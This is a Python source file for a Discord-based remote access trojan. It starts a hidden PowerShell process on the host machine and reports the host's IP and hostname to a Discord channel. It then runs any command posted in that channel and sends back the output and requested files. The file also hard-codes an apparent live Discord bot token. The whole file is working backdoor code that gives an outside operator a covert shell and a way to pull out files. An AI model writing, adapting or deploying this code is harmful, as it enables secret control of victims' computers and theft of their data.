import discord
import requests
import subprocess
import datetime
import time
import aiohttp
import socket

DISCORD_TOKEN = "MTQ2NTY4MzY2Njg4MDY5MjM4Ng.GR3fAk.GEjofS8OghT-gtRszQWzIRmiMHrQBRrxx23u1M"

intents = discord.Intents.default()
intents.message_content = True
client = discord.Client(intents=intents)

ps = subprocess.Popen(
    ["powershell", "-NoLogo", "-NoExit", "-Command", "-"],
    stdout=subprocess.PIPE,
    stderr=subprocess.PIPE,
    stdin=subprocess.PIPE,
    text=True,
    bufsize=1,
    creationflags=subprocess.CREATE_NO_WINDOW,
)

def execute_cmd(cmd):
    marker = "__CMD_DONE__"
    wrapped = f"""
    try {{
        {cmd}
    }} catch {{
        Write-Output "$($_.Exception.Message)"
    }}
    """
    ps.stdin.write(wrapped+"\n")
    ps.stdin.write(f'Write-Output "{marker}"\n')
    ps.stdin.flush()

    output = []
    for line in ps.stdout:
        if marker in line:
            break
        output.append(line.rstrip())

    return "\n".join(output)

async def create_channel():
    global channel
    guild = client.guilds[0]
    ip = requests.get("https://api.ipify.org").text
    hostname = execute_cmd("hostname").split("\n")[0]
    channel = await guild.create_text_channel(hostname)
    await channel.send(f"IP: {ip} | Time: {datetime.datetime.now()}")

async def get_file(filename):
    path = execute_cmd("pwd").split("\n")[-3]
    file_path = path + "\\" + filename

    if not channel:
        print("No channel found")
        return
    
    try:
        await channel.send(
            content="Here's your file!",
            file=discord.File(file_path)
        )
        await channel.send(f"File sent to {channel.mention}!")
    except discord.Forbidden:
        await channel.send("I don't have permission to send files in that channel!")
    except Exception as e:
        await channel.send(f"Error: {e}")
    

@client.event
async def on_ready():
    await create_channel()

@client.event
async def on_message(message):
    if message.content == "reset":
        await create_channel()
        await message.channel.send("Channel reset")
        return
    
    elif message.content == "--exit":
        await client.close()
        exit()
        return

    if not channel or message.channel.id != channel.id:
        return

    if message.author.bot:
        return

    if message.content.startswith("get"):
        await get_file(message.content.split("get")[1].strip())
        return

    result = execute_cmd(message.content) or f'Command Executed.'

    while True:
        await message.channel.send(result[:2000])
        if len(result) < 2000:
            break
        result = result[2000:]

def check_internet(host="8.8.8.8", port=53, timeout=3):
    """Check if internet is available"""
    try:
        socket.create_connection((host, port), timeout=timeout)
        return True
    except OSError:
        return False


def run():
    while not check_internet():
        print("No internet connection. Retrying in 5 seconds...")
        time.sleep(5)
    
    print("Internet available. Starting bot...")
    client.run(DISCORD_TOKEN)